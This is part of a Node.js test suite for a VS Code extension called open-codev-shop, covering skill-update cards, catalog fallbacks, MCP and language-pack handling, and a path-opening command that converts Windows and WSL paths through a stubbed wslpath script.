    assert.strictEqual(argv[0], "install");
    assert.strictEqual(argv[argv.indexOf("--ids") + 1], "mechanus");
    assert.ok(argv.includes("--strict"), "strict install");
    assert.ok(argv.includes("--dest") && argv.includes("--lock"), "dest and lock passed");
    data = await cards();
    nodes = renderTab(data, fakeRepo, "skills");
    article = articleFor(nodes, "mechanus");
    assert.strictEqual(skill(data, "mechanus").outdated, false, "updated card is current");
    assert.strictEqual(
      updateButtons(article).length,
      0,
      "no Update after installing the new commit"
    );

    // 3. Every installed skill matches the catalog: no catalog card shows Update.
    resetDirs();
    makeSkillDir("mechanus");
    makeSkillDir("find-skills");
    makeSkillDir("skill-a");
    makeSkillDir("modern-web-guidance");
    const mechAgents = makeAgentsDir("mechanus");
    writeLock(
      {
        mechanus: entry("mechanus", "mechanus", newCommit),
        "find-skills": entry("find-skills", "find-skills", skillNew),
        "skill-a": entry("skill-a", "agent-skills", packNew),
        "modern-web-guidance": entry("modern-web-guidance", "modern-web", ""),
      },
      { mechanus: { agents_dir: mechAgents } }
    );
    data = await cards();
    nodes = renderTab(data, fakeRepo, "skills");
    for (const card of data.skills.skills.filter((entryItem) => !entryItem.imported)) {
      assert.strictEqual(card.outdated, false, `${card.id} is current`);
      const rendered = articleFor(nodes, card.id);
      if (rendered) {
        assert.strictEqual(
          updateButtons(rendered).length,
          0,
          `${card.id} has no Update button`
        );
      }
    }

    // 4. A pack with one lock entry at an older commit shows Update.
    resetDirs();
    makeSkillDir("skill-a");
    makeSkillDir("skill-b");
    writeLock({
      "skill-a": entry("skill-a", "agent-skills", packOld),
      "skill-b": entry("skill-b", "agent-skills", packNew),
    });
    data = await cards();
    nodes = renderTab(data, fakeRepo, "skills");
    article = articleFor(nodes, "agent-skills");
    item = skill(data, "agent-skills");
    assert.strictEqual(item.outdated, true, "pack outdated");
    assert.strictEqual(item.installedCommit, packOld, "first mismatching lock entry");
    assert.strictEqual(item.availableCommit, packNew);
    assert.strictEqual(updateButtons(article).length, 1, "pack shows one Update");
    assert.ok(
      cardText(article).some((text) =>
        text.includes(
          `Installed: ${packOld.slice(0, 12)} → Available: ${packNew.slice(0, 12)}`
        )
      ),
      "pack meta shows both commits"
    );

    // 5. Missing files and an older commit: only Repair, no Update.
    resetDirs();
    writeLock({ "find-skills": entry("find-skills", "find-skills", skillOld) });
    data = await cards();
    nodes = renderTab(data, fakeRepo, "skills");
    article = articleFor(nodes, "find-skills");
    item = skill(data, "find-skills");
    assert.strictEqual(item.status, "partial");
    assert.strictEqual(item.outdated, false, "partial entry is never outdated");
    assert.strictEqual(updateButtons(article).length, 0, "no Update next to Repair");
    assert.ok(
      buttonsFor(article).some(
        (button) => button.textContent === "Repair" && button.dataset.action === "installSkill"
      ),
      "Repair still shown"
    );

    // 6. Imported skill: its own Update (updateSkill) is the only Update.
    resetDirs();
    makeSkillDir("my-imported");
    writeLock({
      "my-imported": entry("my-imported", "my-imported", oldCommit),
    });
    fs.writeFileSync(
      userFile,
      JSON.stringify({
        version: 1,
        skills: [
          {
            id: "my-imported",
            name: "my-imported",
            description: "Imported skill.",
            type: "git",
            repo: "example/imported",
            ref: "main",
            commit: oldCommit,
            path: "skills/my-imported",
            license: "MIT",
          },
        ],
      })
    );
    data = await cards();
    nodes = renderTab(data, fakeRepo, "skills");
    article = articleFor(nodes, "my-imported");
    item = skill(data, "my-imported");
    assert.strictEqual(item.imported, true);
    assert.strictEqual(item.outdated, false, "imported skill is not outdated");
    let updates = updateButtons(article);
    assert.strictEqual(updates.length, 1, "exactly one Update on imported card");
    assert.strictEqual(updates[0].dataset.action, "updateSkill");
    assert.strictEqual(updates[0].dataset.id, "my-imported");
    assert.ok(
      !String(updates[0].className).includes("primary"),
      "imported Update keeps its style"
    );
    assert.ok(
      buttonsFor(article).some(
        (button) => button.textContent === "Remove" && button.dataset.action === "removeSkill"
      ),
      "imported Remove unchanged"
    );
    fs.rmSync(userFile, { force: true });

    // 7. modern-web with an empty commit: no Update, no Pinned.
    resetDirs();
    makeSkillDir("modern-web-guidance");
    writeLock({
      "modern-web-guidance": entry("modern-web-guidance", "modern-web", ""),
    });
    data = await cards();
    nodes = renderTab(data, fakeRepo, "skills");
    article = articleFor(nodes, "modern-web");
    item = skill(data, "modern-web");
    assert.strictEqual(item.status, "installed");
    assert.strictEqual(item.outdated, false, "empty commit is never outdated");
    assert.strictEqual(updateButtons(article).length, 0, "modern-web has no Update");
    shown = cardText(article);
    assert.ok(
      !shown.some((text) => text.includes("Pinned:")),
      "modern-web has no Pinned line"
    );

    // 8. Missing or invalid repository catalog: cards still load from the
    // bundled catalog and compare against its commit.
    resetDirs();
    makeSkillDir("mechanus");
    const fallbackAgents = makeAgentsDir("mechanus");
    writeLock(
      { mechanus: entry("mechanus", "mechanus", oldCommit) },
      { mechanus: { agents_dir: fallbackAgents } }
    );
    const expectBundledFallback = async (label) => {
      const loaded = await cards();
      const rendered = renderTab(loaded, fakeRepo, "skills");
      const card = articleFor(rendered, "mechanus");
      const entryItem = skill(loaded, "mechanus");
      assert.ok(card, `${label}: cards still render`);
      assert.strictEqual(entryItem.commit, bundledMechanus, `${label}: bundled pin`);
      assert.strictEqual(entryItem.outdated, true, `${label}: outdated by bundled commit`);
      assert.strictEqual(entryItem.availableCommit, bundledMechanus);
      assert.strictEqual(entryItem.installedCommit, oldCommit);
      assert.strictEqual(updateButtons(card).length, 1, `${label}: Update still shown`);
    };
    fs.rmSync(path.join(fakeRepo, "skills", "catalog.json"));
    await expectBundledFallback("missing catalog");
    writeRepoCatalog("{broken");
    await expectBundledFallback("invalid catalog");

    // 9. Valid JSON whose skills is not an array, or entries without a string
    // commit: cards still load and fall back per entry to the bundled commit.
    resetDirs();
    makeSkillDir("mechanus");
    makeSkillDir("find-skills");
    makeSkillDir("skill-a");
    const oddAgents = makeAgentsDir("mechanus");
    writeLock(
      {
        mechanus: entry("mechanus", "mechanus", oldCommit),
        "find-skills": entry("find-skills", "find-skills", oldCommit),
        "skill-a": entry("skill-a", "agent-skills", oldCommit),
      },
      { mechanus: { agents_dir: oddAgents } }
    );
    writeRepoCatalog(JSON.stringify({ version: 1, skills: { id: "mechanus" } }));
    data = await cards();
    nodes = renderTab(data, fakeRepo, "skills");
    assert.strictEqual(
      skill(data, "mechanus").commit,
      bundledMechanus,
      "non-array skills falls back to the bundled pin"
    );
    assert.strictEqual(skill(data, "mechanus").outdated, true);
    assert.strictEqual(updateButtons(articleFor(nodes, "mechanus")).length, 1);
    writeRepoCatalog(
      JSON.stringify({
        version: 1,
        skills: [
          { id: "mechanus", commit: 123 },
          { id: "find-skills", commit: "" },
        ],
      })
    );
    data = await cards();
    assert.strictEqual(
      skill(data, "mechanus").commit,
      bundledMechanus,
      "non-string repository commit falls back to the bundled pin"
    );
    assert.strictEqual(
      skill(data, "find-skills").commit,
      "",
      "empty repository commit is a reference without a pin"
    );
    assert.strictEqual(
      skill(data, "find-skills").outdated,
      false,
      "empty repository commit is never outdated"
    );

    // 10. Update on an outdated pack installs the pack id and clears Update.
    resetDirs();
    makeSkillDir("skill-a");
    makeSkillDir("skill-b");
    writeRepoCatalog(repoCatalog);
    writeLock({
      "skill-a": entry("skill-a", "agent-skills", packOld),
      "skill-b": entry("skill-b", "agent-skills", packNew),
    });
    fs.rmSync(callsFile, { force: true });
    data = await cards();
    nodes = renderTab(data, fakeRepo, "skills");
    assert.strictEqual(updateButtons(articleFor(nodes, "agent-skills")).length, 1);
    await provider.installSkill("agent-skills");
    const packCalls = fs
      .readFileSync(callsFile, "utf8")
      .trim()
      .split("\n")
      .map(JSON.parse);
    const packArgv = packCalls[packCalls.length - 1];
    assert.strictEqual(packArgv[0], "install");
    assert.strictEqual(packArgv[packArgv.indexOf("--ids") + 1], "agent-skills");
    assert.ok(packArgv.includes("--strict"), "strict pack install");
    data = await cards();
    nodes = renderTab(data, fakeRepo, "skills");
    assert.strictEqual(
      skill(data, "agent-skills").outdated,
      false,
      "pack is current after Update"
    );
    assert.strictEqual(
      updateButtons(articleFor(nodes, "agent-skills")).length,
      0,
      "pack shows no Update after Update"
    );
  } finally {
    restoreFile(repoFile, saved.repo);
    restoreFile(lockFile, saved.lock);
    restoreFile(userFile, saved.user);
    for (const [name, dir] of [["skills", skillsRoot], ["agents", agentsRoot]]) {
      fs.rmSync(dir, { recursive: true, force: true });
      const source = path.join(backup, name);
      if (fs.existsSync(source)) fs.cpSync(source, dir, { recursive: true });
    }
    fs.rmSync(backup, { recursive: true, force: true });
    fs.rmSync(fakeRepo, { recursive: true, force: true });
    fs.rmSync(callsFile, { force: true });
  }
}

function testShopPackage() {
  const packageFile = path.join(root, "local-extension/open-codev-shop/package.json");
  const pkg = JSON.parse(fs.readFileSync(packageFile, "utf8"));
  const contributed = pkg.contributes.commands.map((item) => item.command);
  assert.ok(contributed.includes("openCodev.openPath"), "package contributes openCodev.openPath");
  assert.ok(
    (pkg.activationEvents || []).includes("onCommand:openCodev.openPath"),
    "package activates on openCodev.openPath"
  );
}

async function testOpenPath() {
  const handler = commands["openCodev.openPath"];
  assert.ok(handler, "openPath command registered");
  const bin = path.join(home, ".local", "bin");
  const wslpath = path.join(bin, "wslpath");
  const callsFile = path.join(home, "wsl-calls");
  const outFile = path.join(home, "wsl-out");
  const failFile = path.join(home, "wsl-fail");
  fs.mkdirSync(bin, { recursive: true });
  const installWslpath = () =>
    fs.writeFileSync(
      wslpath,
      `#!/bin/sh
{
  printf '%s\\n' "$#"
  for arg in "$@"; do
    printf '%s\\n' "$arg"
  done
} >> '${callsFile}'
[ -f '${failFile}' ] && exit 1
cat '${outFile}'
`,
      { mode: 0o755 }
    );
  installWslpath();

  const readCalls = () => {
    if (!fs.existsSync(callsFile)) return [];
    const lines = fs.readFileSync(callsFile, "utf8").split("\n");
    lines.pop();
    const result = [];
    while (lines.length) {
      const count = Number(lines.shift());
      result.push(lines.splice(0, count));
    }
    return result;
  };
  const openPath = async (value, openError) => {
    ui.errors = [];
    ui.opened = [];
    ui.textDocuments = [];
    ui.asked = [];
    ui.openError = openError;
    if (fs.existsSync(callsFile)) fs.rmSync(callsFile);
    ui.input = value;
    try {
      await handler();
    } finally {
      ui.openError = undefined;
    }
  };
  const expectFolder = (expected, input) => {
    assert.strictEqual(ui.errors.length, 0, `no error for ${input}: ${ui.errors.join("; ")}`);
    assert.strictEqual(ui.opened.length, 1, `one open for ${input}`);
    assert.strictEqual(ui.opened[0].type, "folder", `folder for ${input}`);
    assert.strictEqual(ui.opened[0].uri.fsPath, expected, `path for ${input}`);
    assert.strictEqual(ui.opened[0].force, true, `force for ${input}`);
  };
  const expectWslCalls = (input) => {
    assert.deepStrictEqual(
      readCalls(),
      [["-u", input]],
      `wslpath receives -u and the unchanged path for ${input}`
    );
  };

  const project = path.join(home, "project");
  const linuxProject = path.join(home, "linux-project");
  const tildeChild = path.join(home, "tilde-child");
  const note = path.join(home, "note.txt");
  fs.mkdirSync(project);
  fs.mkdirSync(linuxProject);
  fs.mkdirSync(tildeChild);
  fs.writeFileSync(note, "hello\n");
  fs.writeFileSync(outFile, project + "\n");

  // Windows drive path: converted by wslpath and opened as a folder.
  await openPath("C:\\Users\\me\\project");
  expectWslCalls("C:\\Users\\me\\project");
  expectFolder(project, "C:\\Users\\me\\project");

  // Both drive slashes and both WSL share forms (including forward slashes).
  const winForms = [
    "C:/Users/me/project",
    "\\\\wsl$\\Ubuntu\\home\\me\\project",
    "\\\\wsl.localhost\\Ubuntu\\home\\me\\project",
    "//wsl$/Ubuntu/home/me/project",
    "//wsl.localhost/Ubuntu/home/me/project",
  ];
  for (const form of winForms) {
    await openPath(form);
    expectWslCalls(form);
    expectFolder(project, form);
  }

  // One pair of double quotes is stripped before conversion; an apostrophe stays.
  await openPath('"C:\\Users\\me\\project"');
  expectWslCalls("C:\\Users\\me\\project");
  expectFolder(project, "quoted Windows path");
  const special = "C:\\Users\\me\\my $dir; it's here";
  await openPath('"' + special + '"');
  expectWslCalls(special);
  expectFolder(project, special);

  // Linux absolute and tilde paths open directly without wslpath.
  await openPath(linuxProject);
  assert.deepStrictEqual(readCalls(), [], "no wslpath for Linux path");
  expectFolder(linuxProject, linuxProject);
  await openPath('"' + linuxProject + '"');
  assert.deepStrictEqual(readCalls(), [], "no wslpath for quoted Linux path");
  expectFolder(linuxProject, "quoted Linux path");
  await openPath("~");
  assert.deepStrictEqual(readCalls(), [], "no wslpath for ~");
  expectFolder(home, "~");
  await openPath("~/tilde-child");
  assert.deepStrictEqual(readCalls(), [], "no wslpath for ~/x");
  expectFolder(tildeChild, "~/tilde-child");

  // A binary file opens through vscode.open, not showTextDocument.
  const png = path.join(home, "pixel.png");
  fs.writeFileSync(png, Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0]));
  await openPath(png);
  assert.strictEqual(ui.errors.length, 0, "no error for binary file");
  assert.deepStrictEqual(ui.opened, [{ type: "file", path: png }], "binary file opens");
  assert.strictEqual(ui.textDocuments.length, 0, "binary file does not use showTextDocument");

  // A file opens through vscode.open and leaves the workspace alone.
  await openPath(note);
  assert.strictEqual(ui.errors.length, 0, "no error for file");
  assert.deepStrictEqual(ui.opened, [{ type: "file", path: note }], "file opens in a tab");
  assert.strictEqual(ui.textDocuments.length, 0, "file does not use showTextDocument");
  assert.deepStrictEqual(readCalls(), [], "no wslpath for Linux file");
  fs.writeFileSync(outFile, note + "\n");
  await openPath("C:\\Users\\me\\note.txt");
  expectWslCalls("C:\\Users\\me\\note.txt");
  assert.strictEqual(ui.errors.length, 0, "no error for Windows file");
  assert.deepStrictEqual(
    ui.opened,
    [{ type: "file", path: note }],
    "Windows file opens in a tab"
  );
  fs.writeFileSync(outFile, project + "\n");

  // Errors while opening are reported and the command resolves normally.
  await assert.doesNotReject(() => openPath(note, "no viewer for file"));
  assert.strictEqual(ui.opened.length, 0, "nothing opens when vscode.open fails");
  assert.strictEqual(ui.errors.length, 1, "open file error shown once");
  assert.ok(
    ui.errors[0].includes(`Could not open ${note}`) &&
      ui.errors[0].includes("no viewer for file"),
    `open file error includes path and reason: ${ui.errors[0]}`
  );
  await assert.doesNotReject(() => openPath(linuxProject, "no window for folder"));
  assert.strictEqual(ui.opened.length, 0, "nothing opens when vscode.openFolder fails");
  assert.strictEqual(ui.errors.length, 1, "open folder error shown once");
  assert.ok(
    ui.errors[0].includes(`Could not open ${linuxProject}`) &&
      ui.errors[0].includes("no window for folder"),
    `open folder error includes path and reason: ${ui.errors[0]}`
  );

  // Only the final newline of wslpath output is removed; spaces in the path stay.
  const padded = path.join(home, " padded dir ");
  fs.mkdirSync(padded);
  fs.writeFileSync(outFile, padded + "\r\n");
  await openPath("C:\\Users\\me\\padded");
  expectWslCalls("C:\\Users\\me\\padded");
  expectFolder(padded, "padded Windows path");
  fs.writeFileSync(outFile, project + "\n");

  // A missing path reports the final path and opens nothing.
  const missing = path.join(home, "nope");
  await openPath(missing);
  assert.strictEqual(ui.opened.length, 0, "nothing opens for missing path");
  assert.ok(
    ui.errors[0].includes(`Path does not exist: ${missing}`),
    `missing path error shows converted path: ${ui.errors[0]}`
  );
  fs.writeFileSync(outFile, missing + "\n");
  await openPath("C:\\Users\\me\\nope");
  expectWslCalls("C:\\Users\\me\\nope");
  assert.strictEqual(ui.opened.length, 0, "nothing opens for missing Windows path");
  assert.ok(
    ui.errors[0].includes(`Path does not exist: ${missing}`),
    `missing Windows path error shows converted path: ${ui.errors[0]}`
  );
  fs.writeFileSync(outFile, project + "\n");

  // wslpath failures: outside WSL it says Windows paths work only inside WSL;
  // inside WSL it says the Windows path could not be converted and shows it.
  const savedPath = process.env.PATH;
  const savedDistro = process.env.WSL_DISTRO_NAME;
  const failInput = "C:\\Users\\me\\project";
  try {
    delete process.env.WSL_DISTRO_NAME;
    fs.writeFileSync(failFile, "1");
    await openPath(failInput);
    assert.strictEqual(ui.opened.length, 0, "nothing opens when wslpath fails");
    assert.match(ui.errors[0], /Windows paths work only inside WSL/);
    fs.rmSync(failFile);
    fs.writeFileSync(outFile, "");
    await openPath(failInput);
    assert.strictEqual(ui.opened.length, 0, "nothing opens on empty wslpath output");
    assert.match(ui.errors[0], /Windows paths work only inside WSL/);
    fs.writeFileSync(outFile, project + "\n");
    fs.rmSync(wslpath);
    process.env.PATH = path.join(home, "no-bin");
    try {
      await openPath(failInput);
    } finally {
      process.env.PATH = savedPath;
      installWslpath();
    }
    assert.strictEqual(ui.opened.length, 0, "nothing opens when wslpath is missing");
    assert.match(ui.errors[0], /Windows paths work only inside WSL/);

    process.env.WSL_DISTRO_NAME = "Ubuntu";
    fs.writeFileSync(failFile, "1");
    await openPath(failInput);
    assert.strictEqual(ui.opened.length, 0, "nothing opens when wslpath fails in WSL");
    assert.ok(
      ui.errors[0].includes(`Could not convert Windows path: ${failInput}`),
      `inside WSL error shows the input path: ${ui.errors[0]}`
    );
    assert.ok(
      !ui.errors[0].includes("only inside WSL"),
      `inside WSL error does not say only inside WSL: ${ui.errors[0]}`
    );
    fs.rmSync(failFile);
    fs.writeFileSync(outFile, "");
    await openPath(failInput);
    assert.strictEqual(ui.opened.length, 0, "nothing opens on empty wslpath output in WSL");
    assert.ok(
      ui.errors[0].includes(`Could not convert Windows path: ${failInput}`),
      `inside WSL empty output shows the input path: ${ui.errors[0]}`
    );
    assert.ok(!ui.errors[0].includes("only inside WSL"));
    fs.writeFileSync(outFile, project + "\n");
    fs.rmSync(wslpath);
    process.env.PATH = path.join(home, "no-bin");
    try {
      await openPath(failInput);
    } finally {
      process.env.PATH = savedPath;
      installWslpath();
    }
    assert.strictEqual(ui.opened.length, 0, "nothing opens when wslpath is missing in WSL");
    assert.ok(
      ui.errors[0].includes(`Could not convert Windows path: ${failInput}`),
      `inside WSL missing wslpath shows the input path: ${ui.errors[0]}`
    );
    assert.ok(!ui.errors[0].includes("only inside WSL"));
  } finally {
    process.env.PATH = savedPath;
    if (savedDistro === undefined) delete process.env.WSL_DISTRO_NAME;
    else process.env.WSL_DISTRO_NAME = savedDistro;
    fs.rmSync(failFile, { force: true });
    fs.writeFileSync(outFile, project + "\n");
    installWslpath();
  }

  // ENOENT and ENOTDIR report a missing path; other stat errors show the reason.
  const notDir = path.join(note, "child");
  await openPath(notDir);
  assert.strictEqual(ui.opened.length, 0, "nothing opens for ENOTDIR");
  assert.ok(
    ui.errors[0].includes(`Path does not exist: ${notDir}`),
    `ENOTDIR reports missing path: ${ui.errors[0]}`
  );
  const blockedDir = path.join(home, "blocked");
  const blockedChild = path.join(blockedDir, "inside");
  fs.mkdirSync(blockedDir);
  fs.writeFileSync(blockedChild, "x");
  fs.chmodSync(blockedDir, 0o000);
  try {
    await openPath(blockedChild);
  } finally {
    fs.chmodSync(blockedDir, 0o755);
  }
  assert.strictEqual(ui.opened.length, 0, "nothing opens on EACCES");
  assert.ok(
    ui.errors[0].includes(`Could not access ${blockedChild}`) &&
      /EACCES|permission denied/.test(ui.errors[0]),
    `stat error shows the reason: ${ui.errors[0]}`
  );

  // A relative path asks for a full path.
  await openPath("foo/bar");
  assert.strictEqual(ui.opened.length, 0, "nothing opens for relative path");
  assert.deepStrictEqual(readCalls(), [], "no wslpath for relative path");
  assert.match(ui.errors[0], /full path/);

  // Not full paths either: a drive without a slash and a ~user name.
  for (const form of ["C:", "~user"]) {
    await openPath(form);
    assert.strictEqual(ui.opened.length, 0, `nothing opens for ${form}`);
    assert.match(ui.errors[0], /full path/, `full path error for ${form}`);
    assert.deepStrictEqual(readCalls(), [], `no wslpath for ${form}`);
  }

  // Esc, empty input, whitespace, and quotes only do nothing and show no error.
  for (const value of [undefined, "", "   ", '""', '"   "']) {
    await openPath(value);
    assert.strictEqual(ui.errors.length, 0, `no error for ${JSON.stringify(value)}`);
    assert.strictEqual(ui.opened.length, 0, `nothing opens for ${JSON.stringify(value)}`);
    assert.deepStrictEqual(readCalls(), [], `no wslpath for ${JSON.stringify(value)}`);
  }
}

async function main() {
  require(path.join(root, "local-extension/open-codev-shop/extension.js")).activate({
    subscriptions: [],
    extensionUri: { fsPath: path.join(root, "local-extension/open-codev-shop") },
    globalStorageUri: { fsPath: path.join(home, "User", "globalStorage", "local.shop") },
    globalState: { get() {}, update: async () => {} },
    workspaceState: { get() {}, update: async () => {} },
  });
  assert.ok(provider, "provider registered");

  // No repo known: cards say so and offer no actions.
  let data = await cards();
  assert.ok(data.mcp.servers.length, "MCP catalog loaded");
  assert.ok(data.mcp.servers.every((item) => item.repo === false), "no repo, no MCP actions");

  // Repo saved by install.sh: every tab gets its actions, MCP included.
  fs.writeFileSync(path.join(home, ".config", "opencode", "open-codev.repo"), root + "\n");
  data = await cards();
  for (const item of data.mcp.servers) assert.strictEqual(item.repo, true, `mcp ${item.id}`);
  for (const item of data.skills.skills) assert.strictEqual(item.repo, true, `skill ${item.id}`);
  for (const item of data.languages.languages) assert.strictEqual(item.repo, true, `lang ${item.id}`);

  // No managed MCP: one call, no waiting.
  assert.strictEqual(mcpCalls(), 1, "nothing to wait for without managed MCPs");

  // A managed MCP on a cold service: the card waits past empty and pending.
  fs.rmSync(counter);
  fs.writeFileSync(
    path.join(home, ".config", "opencode", "mcp-managed.json"),
    JSON.stringify({ version: 1, managed: { context7: {} } })
  );
  data = await cards();
  const context7 = data.mcp.servers.find((item) => item.id === "context7");
  assert.strictEqual(context7.state, "connected", "waits for a pending MCP");
  assert.strictEqual(mcpCalls(), 3);

  // Rust and C share CodeLLDB: removing one pack keeps it for the other.
  const pack = (id) => data.languages.languages.find((item) => item.id === id);
  assert.ok(pack("rust").canCreate && !pack("markdown").canCreate);
  assert.ok(Array.isArray(pack("rust").toolsMissing));
  await provider.installLanguage("c");
  await provider.installLanguage("rust");
  data = await cards();
  assert.strictEqual(pack("rust").status, "installed");
  ui.answer = () => "Remove";
  await provider.removeLanguage("rust");
  assert.ok(installed.has("vadimcn.vscode-lldb"), "CodeLLDB kept for C");
  assert.ok(!installed.has("rust-lang.rust-analyzer"));
  assert.ok(!installed.has("tamasfe.even-better-toml"), "Python is not installed");
  await provider.removeLanguage("c");
  assert.strictEqual(installed.size, 0, "nothing left");
  ui.answer = () => undefined;

  // WSL window: the editor reads the Windows profile, not the server folder.
  const windows = path.join(home, "windows", "VSCodium", "User");
  const server = path.join(home, "User", "snippets", "markdown.json");
  fs.mkdirSync(windows, { recursive: true });
  fs.writeFileSync(
    path.join(home, ".config", "opencode", "wsl-editor.json"),
    JSON.stringify({ exe: "x", user_dir: windows })
  );
  vscode.env.remoteName = "wsl";
  await provider.installLanguage("markdown");
  assert.ok(fs.existsSync(path.join(windows, "snippets", "markdown.json")));
  assert.ok(!fs.existsSync(server), "nothing in the WSL server folder");
  data = await cards();
  assert.strictEqual(pack("markdown").status, "installed");
  ui.answer = () => "Remove";
  await provider.removeLanguage("markdown");
  ui.answer = () => undefined;
  assert.ok(!fs.existsSync(path.join(windows, "snippets", "markdown.json")));
  delete vscode.env.remoteName;

  await testMcpImport();
  await testMcpRepairAfterSetToken();
  await testMechanusModels();
  await testImports();
  await testSkillUpdate();
  testShopPackage();
  await testOpenPath();

  console.log("    shop extension cards OK");
}

main()
  .catch((error) => {
    console.error(error);
    process.exitCode = 1;
  })
  .finally(() => fs.rmSync(home, { recursive: true, force: true }));
